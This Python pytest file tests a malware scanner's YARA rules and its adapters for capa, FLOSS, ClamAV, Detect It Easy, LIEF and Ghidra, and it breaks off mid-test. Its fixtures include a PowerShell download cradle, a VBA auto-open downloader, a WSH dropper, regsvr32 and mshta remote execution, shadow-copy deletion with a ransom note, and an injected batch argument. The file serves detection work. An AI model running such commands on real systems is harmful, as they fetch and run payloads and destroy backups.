"""Tests for YARA-X detection, built-in rules and optional external tool adapters.

No real malware is used. The EICAR test string is only ever built in memory from hex and never
written to disk.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from cleancore.core.engine import EngineError, ScanContext
from cleancore.core.evidence import FileIdentity, FileType
from cleancore.detection import capa_engine, clamav_engine, external, floss_engine, yara_engine
from cleancore.detection.findings import Severity, ThreatCategory
from cleancore.reverse_engineering import detect_it_easy_adapter, ghidra_adapter, lief_adapter
from tests.fixtures.builders import DATA, SYNTHETIC_MARKER, TEXT, make_pe

yara_x = pytest.importorskip("yara_x")

# EICAR test string as hex (built in memory only; never written to disk).
EICAR_HEX = (
    "58354f2150254041505b345c505a58353428505e2937434329377d2445494341522d5354414e444152442d"
    "414e544956495255532d544553542d46494c452124482b482a"
)


def eicar_bytes() -> bytes:
    data = bytes.fromhex(EICAR_HEX)
    assert len(data) == 68
    return data


def make_ctx(
    data: bytes,
    settings,
    path: Path | None = None,
    file_type: FileType = FileType.UNKNOWN,
    details: dict | None = None,
) -> ScanContext:
    ident = FileIdentity(
        path=str(path) if path else "<memory>/sample",
        name="sample",
        size=len(data),
        sha256="0" * 64,
        sha512="0" * 128,
        sha1="0" * 40,
        file_type=file_type,
    )
    return ScanContext(data=data, identity=ident, settings=settings, path=path, details=dict(details or {}))


def pe_details_for_default_layout(overlay_offset: int | None) -> dict:
    """details['pe'] equivalent for make_pe()'s fixed layout (headers 0x200, 0x200-aligned sections)."""
    return {
        "sections": [
            {"name": ".text", "raw_offset": 0x200, "raw_size": 0x200},
            {"name": ".data", "raw_offset": 0x400, "raw_size": 0x200},
        ],
        "overlay_offset": overlay_offset,
        "overlay_size": 0,
        "appended_after_signature": None,
        "entry_point_rva": 0x1000,
    }


# ------------------------------------------------------------------------------------------------ YARA


def test_builtin_rules_compile():
    rules, warnings = yara_engine.compile_rules(include_user_rules=False)
    assert rules is not None
    assert warnings == []


def test_yara_engine_available(settings):
    ok, version, detail = yara_engine.YaraEngine(settings).available()
    assert ok, detail
    assert version


def test_synthetic_marker_detected_in_memory(settings):
    engine = yara_engine.YaraEngine(settings)
    ctx = make_ctx(b"harmless prefix " + SYNTHETIC_MARKER + b" suffix", settings)
    findings = engine.run(ctx)
    marker = [f for f in findings if f.evidence["rule"] == "CleanCore_Synthetic_Test_Marker"]
    assert len(marker) == 1
    f = marker[0]
    assert f.kind == "detection"
    assert f.severity >= Severity.HIGH
    assert f.confidence == 1.0
    assert f.category == ThreatCategory.TEST_SIGNATURE
    assert f.location == "file"
    assert f.evidence["first_offset"] == len(b"harmless prefix ")
    assert ctx.details["yara"][0]["rule"] == "CleanCore_Synthetic_Test_Marker"


def test_synthetic_marker_utf16(settings):
    data = SYNTHETIC_MARKER.decode().encode("utf-16-le")
    names = [m["rule"] for m in yara_engine.YaraEngine(settings).scan_bytes(data)]
    assert "CleanCore_Synthetic_Test_Marker" in names


def test_eicar_rule_from_hex_in_memory(settings):
    engine = yara_engine.YaraEngine(settings)
    names = [m["rule"] for m in engine.scan_bytes(eicar_bytes())]
    assert "CleanCore_EICAR_Test_File" in names
    # trailing whitespace is allowed by the EICAR spec
    assert "CleanCore_EICAR_Test_File" in [m["rule"] for m in engine.scan_bytes(eicar_bytes() + b"\r\n")]
    # not anchored at offset 0 -> no match
    assert "CleanCore_EICAR_Test_File" not in [m["rule"] for m in engine.scan_bytes(b"x" + eicar_bytes())]
    # inside a large file -> no match
    assert "CleanCore_EICAR_Test_File" not in [
        m["rule"] for m in engine.scan_bytes(eicar_bytes() + b"\0" * 400)
    ]


def test_no_eicar_literal_in_repository_sources():
    root = Path(__file__).resolve().parents[1]
    needle = eicar_bytes()[:28]  # the distinctive 28-byte prefix, kept in memory only
    for p in list((root / "src").rglob("*")) + list((root / "tests").rglob("*")):
        if p.is_file() and p.suffix in {".py", ".yar", ".yara", ".java", ".md", ".txt", ".json"}:
            assert needle not in p.read_bytes(), p


def test_offset_mapping_overlay_with_make_pe(settings):
    data = make_pe(overlay=b"\x00" * 32 + SYNTHETIC_MARKER)
    ctx = make_ctx(
        data, settings, file_type=FileType.PE, details={"pe": pe_details_for_default_layout(0x600)}
    )
    findings = yara_engine.YaraEngine(settings).run(ctx)
    marker = next(f for f in findings if f.evidence["rule"] == "CleanCore_Synthetic_Test_Marker")
    assert marker.evidence["first_offset"] == 0x600 + 32
    assert marker.location == "overlay"
    assert marker.evidence["locations"] == ["overlay"]


def test_offset_mapping_section_with_make_pe(settings):
    data = make_pe(sections=[(".text", b"\xc3" * 16, TEXT), (".evil", b"\0" * 8 + SYNTHETIC_MARKER, DATA)])
    ctx = make_ctx(
        data,
        settings,
        file_type=FileType.PE,
        details={
            "pe": {
                "sections": [
                    {"name": ".text", "raw_offset": 0x200, "raw_size": 0x200},
                    {"name": ".evil", "raw_offset": 0x400, "raw_size": 0x200},
                ],
                "overlay_offset": None,
            }
        },
    )
    findings = yara_engine.YaraEngine(settings).run(ctx)
    marker = next(f for f in findings if f.evidence["rule"] == "CleanCore_Synthetic_Test_Marker")
    assert marker.location == "section:.evil"


def test_location_for_offset_vocabulary():
    pe = pe_details_for_default_layout(0x600)
    pe["appended_after_signature"] = {"offset": 0x700, "size": 0x40, "all_zero": False}
    f = yara_engine.location_for_offset
    assert f(0x10, pe) == "header"
    assert f(0x210, pe) == "section:.text"
    assert f(0x450, pe) == "section:.data"
    assert f(0x650, pe) == "overlay"
    assert f(0x710, pe) == "appended_after_signature"
    assert f(0x10, None) == "file"
    assert f(None, pe) == "file"
    assert f(0x10, {"sections": "garbage", "overlay_offset": "x"}) == "file"


@pytest.mark.parametrize(
    ("sample", "rule", "kind"),
    [
        (
            b"powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\"",
            "CleanCore_PowerShell_Download_Cradle",
            "detection",
        ),
        (
            b"Sub AutoOpen()\r\n  r = URLDownloadToFile(0, u, p, 0, 0)\r\n  Shell p, 0\r\nEnd Sub",
            "CleanCore_VBA_AutoExec_Downloader",
            "detection",
        ),
        (
            (
                b'var x=new ActiveXObject("MSXML2.XMLHTTP");'
                b'var s=new ActiveXObject("ADODB.Stream");s.SaveToFile(p);'
                b'var w=new ActiveXObject("WScript.Shell");w.Run(p);'
            ),
            "CleanCore_WSH_Script_Dropper",
            "detection",
        ),
        (
            b"regsvr32 /s /n /u /i:http://example.invalid/x.sct scrobj.dll",
            "CleanCore_LOLBin_Script_Execution_Strong",
            "detection",
        ),
        (b"mshta https://example.invalid/a.hta", "CleanCore_LOLBin_Remote_Content", "indicator"),
        (b"vssadmin.exe delete shadows /all /quiet", "CleanCore_Shadow_Copy_Deletion", "indicator"),
        (
            (
                b"vssadmin delete shadows /all /quiet\n"
                b"Your files have been encrypted. Pay in bitcoin for the decryption key."
            ),
            "CleanCore_Ransomware_Note_And_Recovery_Inhibition",
            "detection",
        ),
    ],
)
def test_script_rules(settings, sample, rule, kind):
    ctx = make_ctx(sample, settings, file_type=FileType.SCRIPT)
    findings = yara_engine.YaraEngine(settings).run(ctx)
    hit = [f for f in findings if f.evidence["rule"] == rule]
    assert hit, [f.evidence["rule"] for f in findings]
    assert hit[0].kind == kind


def test_pe_downloader_strings_are_indicators(settings):
    data = make_pe(
        sections=[(".text", b"\xc3" * 16, TEXT), (".rdata", b"URLDownloadToFileW\0WinExec\0", DATA)]
    )
    findings = yara_engine.YaraEngine(settings).run(make_ctx(data, settings, file_type=FileType.PE))
    hit = [f for f in findings if f.evidence["rule"] == "CleanCore_PE_Downloader_Execute"]
    assert hit and hit[0].kind == "indicator"


def test_benign_content_has_no_matches(settings):
    benign = [
        b"Quarterly report. PowerShell and Excel were used to build the workbook.",
        make_pe(),
        b'Sub AutoOpen()\r\n MsgBox "Hello"\r\nEnd Sub',
        b"",
    ]
    engine = yara_engine.YaraEngine(settings)
    for data in benign:
        assert engine.scan_bytes(data) == [], data[:40]


def test_user_rules_loaded_and_broken_rules_skipped(settings, isolated_home):
    rules_dir = isolated_home / "rules"
    rules_dir.mkdir(parents=True)
    (rules_dir / "mine.yar").write_text(
        'rule User_Rule { meta: severity = "low" strings: $a = "user-defined-test-token" condition: $a }',
        encoding="utf-8",
    )
    (rules_dir / "broken.yar").write_text("rule Broken { condition: $nope }", encoding="utf-8")
    engine = yara_engine.YaraEngine(settings)
    ok, _, detail = engine.available()
    assert ok
    assert detail and "broken.yar" in detail
    findings = engine.run(make_ctx(b"..user-defined-test-token..", settings))
    assert len(findings) == 1
    f = findings[0]
    assert f.evidence["rule"] == "User_Rule"
    assert f.kind == "indicator"  # no kind meta -> never counts as proof
    assert f.severity == Severity.LOW
    assert f.category == ThreatCategory.SIGNATURE


def test_yara_unavailable_when_module_missing(settings, monkeypatch):
    monkeypatch.setattr(yara_engine, "_yara_x", None)
    ok, _, detail = yara_engine.YaraEngine(settings).available()
    assert not ok
    assert "yara-x" in detail


# ------------------------------------------------------------------------------- external helpers


def test_find_tool_configured_and_missing(tmp_path, monkeypatch):
    exe = tmp_path / "capa.exe"
    exe.write_bytes(b"")
    assert external.find_tool(str(exe), ["capa"]) == str(exe)
    assert external.find_tool(str(tmp_path), ["capa.exe"]) == str(exe)
    monkeypatch.setattr(external.shutil, "which", lambda name: None)
    assert external.find_tool(str(tmp_path / "missing.exe"), ["definitely-not-a-tool-xyz"]) is None


def test_run_tool_errors():
    py = sys.executable
    with pytest.raises(external.ToolError, match="timed out"):
        external.run_tool([py, "-c", "import time; time.sleep(10)"], timeout=0.5)
    with pytest.raises(external.ToolError, match="status 3"):
        external.run_tool([py, "-c", "import sys; sys.exit(3)"])
    proc = external.run_tool([py, "-c", "import sys; print('ok'); sys.exit(1)"], ok_returncodes=(0, 1))
    assert proc.stdout.strip() == "ok"
    with pytest.raises(external.ToolError, match="could not start"):
        external.run_tool([str(Path(py).parent / "no-such-tool-xyz.exe")])


def test_batch_launcher_argument_injection_refused():
    with pytest.raises(external.ToolError):
        external.check_batch_args(["C:\\ghidra\\support\\analyzeHeadless.bat", "a & calc"])
    with pytest.raises(external.ToolError):
        external.check_batch_args(["x.CMD", "%PATH%"])
    external.check_batch_args(["x.exe", "a & b"])  # not a batch file: no cmd.exe parsing
    external.check_batch_args(["x.bat", "C:\\Program Files\\a b\\c.bin"])


def _no_tools(monkeypatch):
    monkeypatch.setattr(external.shutil, "which", lambda name: None)


def test_missing_external_tools(settings, monkeypatch, tmp_path):
    """Every optional external adapter reports unavailable (no crash) when its tool is missing."""
    _no_tools(monkeypatch)
    s = settings.model_copy(deep=True)
    s.enable_clamav = True
    s.enable_ghidra = True
    s.tools.capa = str(tmp_path / "nope" / "capa.exe")
    engines = [
        capa_engine.CapaEngine(s),
        floss_engine.FlossEngine(s),
        clamav_engine.ClamAVEngine(s),
        detect_it_easy_adapter.DIEEngine(s),
        ghidra_adapter.GhidraEngine(s),
    ]
    sample = tmp_path / "sample.bin"
    sample.write_bytes(make_pe())
    for e in engines:
        st = e.status()
        assert st.available is False, e.name
        assert st.optional is True
        assert st.detail
        # a tool that vanished after the availability probe is an engine error, never a silent clean run
        with pytest.raises(EngineError):
            e.run(make_ctx(sample.read_bytes(), s, path=sample, file_type=FileType.PE))


def test_disabled_tools_unavailable(settings):
    assert not clamav_engine.ClamAVEngine(settings).available()[0]  # fixture disables ClamAV
    assert "disabled" in ghidra_adapter.GhidraEngine(settings).available()[2]


def _fake_tool(monkeypatch, module, stdout: str, returncode: int = 0, record: list | None = None):
    monkeypatch.setattr(module, "find_tool", lambda *a, **k: "C:\\tools\\fake.exe")

    def fake_run(argv, timeout=None, ok_returncodes=(0,), cwd=None):
        if record is not None:
            record.append(list(argv))
        if returncode not in tuple(ok_returncodes):
            raise external.ToolError(f"fake exited {returncode}", returncode=returncode)
        return subprocess.CompletedProcess(argv, returncode, stdout=stdout, stderr="")

    monkeypatch.setattr(module, "run_tool", fake_run)


# ------------------------------------------------------------------------------------------- capa

CAPA_JSON = {
    "meta": {"version": "10.0.0", "analysis": {"format": "pe", "arch": "i386", "os": "windows"}},
    "rules": {
        "check for debugger via API": {
            "meta": {
                "name": "check for debugger via API",
                "namespace": "anti-analysis/anti-debugging/debugger-detection",
                "attack": [{"tactic": "Defense Evasion", "technique": "Debugger Evasion", "id": "T1622"}],
                "mbc": [{"objective": "Anti-Behavioral Analysis", "id": "B0001.002"}],
            },
            "matches": [[{"type": "absolute", "value": 4096}, {}]],
        },
        "send HTTP request": {
            "meta": {"name": "send HTTP request", "namespace": "communication/http/client"},
            "matches": [[{}, {}]],
        },
        "linked against ZLIB": {
            "meta": {"name": "linked against ZLIB", "namespace": "linking/static/zlib"},
            "matches": [],
        },
        "contain loop": {"meta": {"name": "contain loop", "namespace": "", "lib": True}, "matches": []},
    },
}


def test_capa_parsing(settings, monkeypatch, tmp_path):
    sample = tmp_path / "a.exe"
    sample.write_bytes(make_pe())
    calls: list = []
    _fake_tool(monkeypatch, capa_engine, "capa: log line\n" + json.dumps(CAPA_JSON), record=calls)
    engine = capa_engine.CapaEngine(settings)
    ctx = make_ctx(sample.read_bytes(), settings, path=sample, file_type=FileType.PE)
    assert engine.applies(ctx)
    findings = engine.run(ctx)
    assert calls[0][1] == "-j" and calls[0][-1] == str(sample.resolve())
    caps = {f.title: f for f in findings if f.kind == "indicator"}
    assert caps["Capability: check for debugger via API"].severity == Severity.MEDIUM
    assert caps["Capability: send HTTP request"].severity == Severity.LOW
    assert all(f.category == ThreatCategory.CAPABILITY for f in caps.values())
    assert not any(f.kind == "detection" for f in findings)
    assert "T1622 Debugger Evasion" in caps["Capability: check for debugger via API"].evidence["attack"]
    names = [c["name"] for c in ctx.details["capa"]["capabilities"]]
    assert "contain loop" not in names and "linked against ZLIB" in names
    assert any(f.kind == "info" and "3 capabilities" in f.title for f in findings)


def test_capa_bad_output_raises_engine_error(settings, monkeypatch, tmp_path):
    sample = tmp_path / "a.exe"
    sample.write_bytes(make_pe())
    _fake_tool(monkeypatch, capa_engine, "not json at all")
    ctx = make_ctx(b"MZ", settings, path=sample, file_type=FileType.PE)
    with pytest.raises(EngineError, match="capa"):
        capa_engine.CapaEngine(settings).run(ctx)
    assert "error" in ctx.details["capa"]
    _fake_tool(monkeypatch, capa_engine, "", returncode=14)
    with pytest.raises(EngineError, match="exited 14"):
        capa_engine.CapaEngine(settings).run(make_ctx(b"MZ", settings, path=sample, file_type=FileType.PE))


def test_capa_not_applicable_without_path_or_non_pe(settings):
    e = capa_engine.CapaEngine(settings)
    assert not e.applies(make_ctx(b"MZ", settings, file_type=FileType.PE))
    assert not e.applies(make_ctx(b"%PDF", settings, path=Path("x.pdf"), file_type=FileType.PDF))


# ------------------------------------------------------------------------------------------- FLOSS

FLOSS_JSON = {
    "metadata": {"version": "3.1.1"},
    "strings": {
        "static_strings": [{"string": "kernel32.dll", "offset": 10, "encoding": "ASCII"}],
        "stack_strings": [
            {
                "function": 4096,
                "string": "IEX (New-Object Net.WebClient).DownloadString('http://e.invalid/a')",
                "encoding": "ASCII",
            }
        ],
        "tight_strings": [],
        "decoded_strings": [{"address": 1, "string": SYNTHETIC_MARKER.decode(), "encoding": "UTF-16LE"}],
        "language_strings": [],
    },
}


def test_floss_parsing_and_embedded_scan(settings, monkeypatch, tmp_path):
    sample = tmp_path / "a.exe"
    sample.write_bytes(make_pe())
    calls: list = []
    _fake_tool(monkeypatch, floss_engine, json.dumps(FLOSS_JSON), record=calls)
    yara = yara_engine.YaraEngine(settings)
    seen: list = []

    def scan_embedded(label: str, blob: bytes):
        seen.append((label, blob))
        sub = make_ctx(blob, settings)
        return [f.model_copy(update={"location": label}) for f in yara.run(sub)]

    ctx = make_ctx(sample.read_bytes(), settings, path=sample, file_type=FileType.PE)
    ctx.scan_embedded = scan_embedded
    findings = floss_engine.FlossEngine(settings).run(ctx)
    assert calls[0][:3] == ["C:\\tools\\fake.exe", "-j", "-q"]
    assert seen and seen[0][0] == "floss:decoded"
    rules = {f.evidence.get("rule") for f in findings if f.location == "floss:decoded"}
    assert "CleanCore_Synthetic_Test_Marker" in rules
    assert "CleanCore_PowerShell_Download_Cradle" in rules
    assert ctx.details["floss"]["counts"] == {"decoded": 1, "stack": 1, "tight": 0, "static": 1}
    assert any(f.kind == "info" and "2 obfuscated strings" in f.title for f in findings)


def test_floss_handles_garbage(settings, monkeypatch, tmp_path):
    sample = tmp_path / "a.exe"
    sample.write_bytes(b"MZ")
    _fake_tool(monkeypatch, floss_engine, '{"strings": "not-a-dict", "metadata": 5}')
    ctx = make_ctx(b"MZ", settings, path=sample, file_type=FileType.PE)
    findings = floss_engine.FlossEngine(settings).run(ctx)
    assert ctx.details["floss"]["counts"]["decoded"] == 0
    assert all(f.kind == "info" for f in findings)


# ------------------------------------------------------------------------------------------ ClamAV


def test_clamav_found_lines(settings, monkeypatch, tmp_path):
    s = settings.model_copy(update={"enable_clamav": True})
    sample = tmp_path / "x.bin"
    sample.write_bytes(b"inert")
    out = (
        f"{sample}: Win.Trojan.Agent-12345 FOUND\n"
        f"{sample}: PUA.Win.Tool.Packed-1 FOUND\n"
        f"C:\\other path\\y.doc: Doc.Downloader.Generic-1 FOUND\n"
        "LibClamAV Warning: something\n"
    )
    _fake_tool(monkeypatch, clamav_engine, out, returncode=1)
    ctx = make_ctx(b"inert", s, path=sample)
    findings = clamav_engine.ClamAVEngine(s).run(ctx)
    by_sig = {f.evidence["signature"]: f for f in findings}
    assert set(by_sig) == {"Win.Trojan.Agent-12345", "PUA.Win.Tool.Packed-1", "Doc.Downloader.Generic-1"}
    trojan = by_sig["Win.Trojan.Agent-12345"]
    assert trojan.kind == "detection" and trojan.severity == Severity.HIGH and trojan.confidence == 0.85
    assert trojan.source == "clamav"
    assert by_sig["PUA.Win.Tool.Packed-1"].kind == "indicator"
    assert by_sig["Doc.Downloader.Generic-1"].category == ThreatCategory.DOWNLOADER
    assert ctx.details["clamav"]["returncode"] == 1


def test_clamav_clean_and_error(settings, monkeypatch, tmp_path):
    s = settings.model_copy(update={"enable_clamav": True})
    sample = tmp_path / "x.bin"
    sample.write_bytes(b"inert")
    _fake_tool(monkeypatch, clamav_engine, f"{sample}: OK\n", returncode=0)
    assert clamav_engine.ClamAVEngine(s).run(make_ctx(b"inert", s, path=sample)) == []
    _fake_tool(monkeypatch, clamav_engine, "", returncode=2)
    ctx = make_ctx(b"inert", s, path=sample)
    with pytest.raises(EngineError, match="ClamAV"):
        clamav_engine.ClamAVEngine(s).run(ctx)
    assert "error" in ctx.details["clamav"]


# --------------------------------------------------------------------------------- Detect It Easy

DIE_JSON_V3 = {
    "detects": [
        {
            "filetype": "PE32",
            "parentfilepart": "Header",
            "values": [
                {
                    "info": "",
                    "name": "UPX",
                    "string": "Packer: UPX(3.96)[NRV,brute]",
                    "type": "Packer",
                    "version": "3.96",
                },
                {
                    "info": "",
                    "name": "Microsoft Visual C/C++",
                    "string": "Compiler: MSVC",
                    "type": "Compiler",
                    "version": "19.36",
                },
                {
                    "info": "",
                    "name": "Generic",
                    "string": "(Heur)Protector: Generic",
                    "type": "(Heur)Protector",
                    "version": "",
                },
            ],
        }
    ]
}
DIE_JSON_OLD = {
    "filetype": "PE32",
    "detects": [
        {"name": "VMProtect", "type": "protector", "version": "3.x", "string": "protector: VMProtect(3.x)"},
        {
            "name": "Microsoft Linker",
            "type": "linker",
            "version": "14.0",
            "string": "linker: Microsoft Linker(14.0)",
        },
    ],
}


def test_die_parsing_v3(settings, monkeypatch, tmp_path):
    sample = tmp_path / "a.exe"
    sample.write_bytes(b"MZ")
    _fake_tool(monkeypatch, detect_it_easy_adapter, json.dumps(DIE_JSON_V3))
    ctx = make_ctx(b"MZ", settings, path=sample, file_type=FileType.PE)
    findings = detect_it_easy_adapter.DIEEngine(settings).run(ctx)
    packers = [f for f in findings if f.category == ThreatCategory.PACKER]
    assert {f.evidence["name"] for f in packers} == {"UPX", "Generic"}
    assert all(f.kind == "indicator" for f in packers)
    upx = next(f for f in packers if f.evidence["name"] == "UPX")
    heur = next(f for f in packers if f.evidence["name"] == "Generic")
    assert upx.severity == Severity.LOW and heur.confidence < upx.confidence
    info = [f for f in findings if f.kind == "info"]
    assert info and "Microsoft Visual C/C++" in info[0].description
    assert ctx.details["die"]["filetypes"] == ["PE32"]


def test_die_parsing_old_format(settings, monkeypatch, tmp_path):
    sample = tmp_path / "a.exe"
    sample.write_bytes(b"MZ")
    _fake_tool(monkeypatch, detect_it_easy_adapter, json.dumps(DIE_JSON_OLD))
    findings = detect_it_easy_adapter.DIEEngine(settings).run(make_ctx(b"MZ", settings, path=sample))
    vmp = [f for f in findings if f.category == ThreatCategory.PACKER]
    assert len(vmp) == 1 and vmp[0].severity == Severity.MEDIUM and vmp[0].kind == "indicator"
    assert not any(f.kind == "detection" for f in findings)


# ------------------------------------------------------------------------------------------- LIEF

lief_available = pytest.mark.skipif(lief_adapter._get_lief() is None, reason="lief not installed")


@lief_available
def test_lief_parses_pe_and_agrees(settings):
    data = make_pe(overlay=b"OVERLAY")
    ctx = make_ctx(
        data,
        settings,
        file_type=FileType.PE,
        details={"pe": {"sections": [{"name": ".text"}, {"name": ".data"}], "entry_point_rva": 0x1000}},
    )
    engine = lief_adapter.LiefEngine(settings)
    assert engine.available()[0]
    findings = engine.run(ctx)
    assert [f.kind for f in findings] == ["info"]
    lief_info = ctx.details["lief"]
    assert lief_info["format"] == "PE" and lief_info["section_count"] == 2
    assert lief_info["entry_point_rva"] == 0x1000
    assert lief_info["cross_check"] == []


@lief_available
def test_lief_cross_check_mismatch(settings):
    ctx = make_ctx(
        make_pe(),
        settings,
        file_type=FileType.PE,
        details={
            "pe": {
                "sections": [{"name": ".text"}, {"name": ".data"}, {"name": ".rsrc"}],
                "entry_point_rva": 0x2000,
            }
        },
    )
    findings = lief_adapter.LiefEngine(settings).run(ctx)
    bad = [f for f in findings if f.category == ThreatCategory.MALFORMED]
    assert len(bad) == 1 and bad[0].kind == "indicator"
    assert len(bad[0].evidence["mismatches"]) == 2


@lief_available
def test_lief_handles_garbage(settings):
    engine = lief_adapter.LiefEngine(settings)
    ctx = make_ctx(b"MZ" + b"\xff" * 300, settings, file_type=FileType.PE, details={"pe": {"sections": []}})
    findings = engine.run(ctx)
    assert ctx.details["lief"] == {"parsed": False}
    assert findings and findings[0].kind == "indicator" and findings[0].severity == Severity.LOW
    ctx2 = make_ctx(b"MZ\x00", settings, file_type=FileType.PE)
    assert engine.run(ctx2) == []
    assert not engine.applies(make_ctx(b"hello", settings, file_type=FileType.TEXT))


@lief_available
def test_lief_parse_exception_is_contained(settings, monkeypatch):
    class Boom:
        class PE:
            Binary = object

            @staticmethod
            def parse(_):
                raise RuntimeError("native parser exploded")

    monkeypatch.setattr(lief_adapter, "_lief", Boom)
    assert lief_adapter.parse_bytes(make_pe()) is None


# ------------------------------------------------------------------------------------------ Ghidra


def test_ghidra_command_construction(tmp_path):
    cmd = ghidra_adapter.build_command(
        "C:\\ghidra\\support\\analyzeHeadless.bat",
        tmp_path / "proj",
        tmp_path / "sample.bin",
        tmp_path / "out.json",
        240,
    )
    assert cmd[0].endswith("analyzeHeadless.bat")
    assert cmd[1] == str(tmp_path / "proj") and cmd[2] == "CleanCoreProj"
    assert cmd[cmd.index("-import") + 1] == str(tmp_path / "sample.bin")
    i = cmd.index("-postScript")
    assert cmd[i + 1] == "CleanCoreExport.java" and cmd[i + 2] == str(tmp_path / "out.json")
    assert Path(cmd[cmd.index("-scriptPath") + 1], "CleanCoreExport.java").is_file()
    assert "-readOnly" in cmd and "-deleteProject" in cmd
    assert cmd[cmd.index("-analysisTimeoutPerFile") + 1] == "240"


GHIDRA_JSON = {
    "program": "sample.bin",
    "language": "x86:LE:32:default",
    "compiler": "windows",
    "function_count": 42,
    "entry_points": ["00401000"],
    "external_functions": ["CreateRemoteThread", "VirtualAllocEx", "WriteProcessMemory"],
    "suspicious_functions": [
        {
            "name": "FUN_00401200",
            "address": "00401200",
            "apis": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"],
        }
    ],
}


def test_ghidra_run_with_fake_headless(settings, monkeypatch, tmp_path):
    s = settings.model_copy(update={"enable_ghidra": True})
    monkeypatch.setattr(
        ghidra_adapter, "find_tool", lambda *a, **k: "C:\\ghidra\\support\\analyzeHeadless.bat"
    )
    calls: list = []

    def fake_run(argv, timeout=None, ok_returncodes=(0,), cwd=None):
        calls.append(list(argv))
        out = Path(argv[argv.index("-postScript") + 2])
        out.write_text(json.dumps(GHIDRA_JSON), encoding="utf-8")
        return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

    monkeypatch.setattr(ghidra_adapter, "run_tool", fake_run)
    sample = tmp_path / "weird & name%.exe"
    sample.write_bytes(make_pe())
    ctx = make_ctx(sample.read_bytes(), s, path=sample, file_type=FileType.PE)
    engine = ghidra_adapter.GhidraEngine(s)
    assert engine.applies(ctx)
    findings = engine.run(ctx)
    imported = calls[0][calls[0].index("-import") + 1]
    assert Path(imported).name == "sample.bin"  # hostile name never reaches the batch command line
    assert not Path(imported).exists()  # temp dir cleaned up
    api = [f for f in findings if f.category == ThreatCategory.SUSPICIOUS_API]
    assert api and api[0].kind == "indicator" and api[0].severity == Severity.MEDIUM
    assert ctx.details["ghidra"]["function_count"] == 42


def test_ghidra_missing_output_raises_engine_error(settings, monkeypatch, tmp_path):
    s = settings.model_copy(update={"enable_ghidra": True})
    monkeypatch.setattr(ghidra_adapter, "find_tool", lambda *a, **k: "C:\\ghidra\\analyzeHeadless.bat")
    monkeypatch.setattr(
        ghidra_adapter,
        "run_tool",
        lambda argv, timeout=None, ok_returncodes=(0,), cwd=None: subprocess.CompletedProcess(
            argv, 0, "", ""
        ),
    )
    sample = tmp_path / "a.exe"
    sample.write_bytes(b"MZ")
    with pytest.raises(EngineError, match="without producing the export"):
        ghidra_adapter.GhidraEngine(s).run(make_ctx(b"MZ", s, path=sample, file_type=FileType.PE))


def test_ghidra_json_parser_is_defensive():
    parsed = ghidra_adapter.parse_ghidra_json(
        '{"function_count": true, "suspicious_functions": [1, {"apis": 5}]}'
    )
    assert parsed["function_count"] is None
    assert parsed["suspicious_functions"] == [{"name": "?", "address": "", "apis": []}]
    with pytest.raises(TypeError):
        ghidra_adapter.parse_ghidra_json("[]")


# ------------------------------------------------------------------ process-tree containment (finding #8)


def _pid_alive(pid: int, wait: float = 0.0) -> bool:
    """True if ``pid`` is still running after waiting up to ``wait`` seconds for it to exit."""
    if sys.platform == "win32":
        import ctypes

        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        k32.OpenProcess.restype = ctypes.c_void_p
        h = k32.OpenProcess(0x00100000 | 0x1000, False, pid)  # SYNCHRONIZE | QUERY_LIMITED_INFORMATION
        if not h:
            return False
        try:
            return k32.WaitForSingleObject(ctypes.c_void_p(h), int(wait * 1000)) != 0  # 0 = signaled/exited
        finally:
            k32.CloseHandle(ctypes.c_void_p(h))
    import os
    import time

    deadline = time.monotonic() + wait
    while True:
        try:
            os.kill(pid, 0)
        except OSError:
            return False
        if time.monotonic() >= deadline:
            return True
        time.sleep(0.1)


def _tree_script(pidfile: Path, parent_sleeps: bool) -> str:
    """Harmless parent that starts a sleeping Python grandchild (inheriting stdout/stderr) and records its pid."""
    return (
        "import subprocess, sys, time\n"
        "p = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)'])\n"
        f"open({str(pidfile)!r}, 'w').write(str(p.pid))\n"
        "print('started', flush=True)\n"
        + ("time.sleep(60)\n" if parent_sleeps else "")
    )


def _read_pid(pidfile: Path) -> int:
    import time

    for _ in range(100):
        if pidfile.is_file() and pidfile.read_text().strip():
            return int(pidfile.read_text())
        time.sleep(0.05)
    raise AssertionError("grandchild pid not written")


def test_run_tool_timeout_kills_whole_process_tree(tmp_path):
    import time

    pidfile = tmp_path / "grandchild.pid"
    t0 = time.monotonic()
    with pytest.raises(external.ToolError, match="timed out"):
        external.run_tool([sys.executable, "-c", _tree_script(pidfile, parent_sleeps=True)], timeout=3)
    assert time.monotonic() - t0 < 20
    assert not _pid_alive(_read_pid(pidfile), wait=5), "grandchild survived the timeout"


def test_run_tool_not_blocked_by_grandchild_holding_output(tmp_path):
    """The tool exits but leaves a child holding the inherited stdout/stderr: run_tool must still return."""
    import time

    pidfile = tmp_path / "grandchild.pid"
    t0 = time.monotonic()
    proc = external.run_tool([sys.executable, "-c", _tree_script(pidfile, parent_sleeps=False)], timeout=30)
    assert time.monotonic() - t0 < 20
    assert "started" in proc.stdout
    if sys.platform == "win32":  # job closed with KILL_ON_JOB_CLOSE: no orphan left behind
        assert not _pid_alive(_read_pid(pidfile), wait=5)


# ------------------------------------------------------------- engines raise EngineError (finding #9)


def test_yara_timeout_raises_engine_error(settings, monkeypatch):
    engine = yara_engine.YaraEngine(settings)

    def boom(_data):
        raise yara_x.TimeoutError("timeout")

    monkeypatch.setattr(engine, "scan_bytes", boom)
    ctx = make_ctx(b"data", settings)
    with pytest.raises(EngineError, match="exceeded"):
        engine.run(ctx)
    assert ctx.details["yara"] == []

    def broken(_data):
        raise RuntimeError("scanner crashed")

    monkeypatch.setattr(engine, "scan_bytes", broken)
    with pytest.raises(EngineError, match="scanner crashed"):
        engine.run(make_ctx(b"data", settings))


@pytest.mark.parametrize(
    ("module", "engine_cls", "key"),
    [
        (floss_engine, "FlossEngine", "floss"),
        (detect_it_easy_adapter, "DIEEngine", "die"),
    ],
)
def test_external_engine_tool_failure_raises(settings, monkeypatch, tmp_path, module, engine_cls, key):
    sample = tmp_path / "a.exe"
    sample.write_bytes(make_pe())
    _fake_tool(monkeypatch, module, "", returncode=9)
    ctx = make_ctx(b"MZ", settings, path=sample, file_type=FileType.PE)
    with pytest.raises(EngineError):
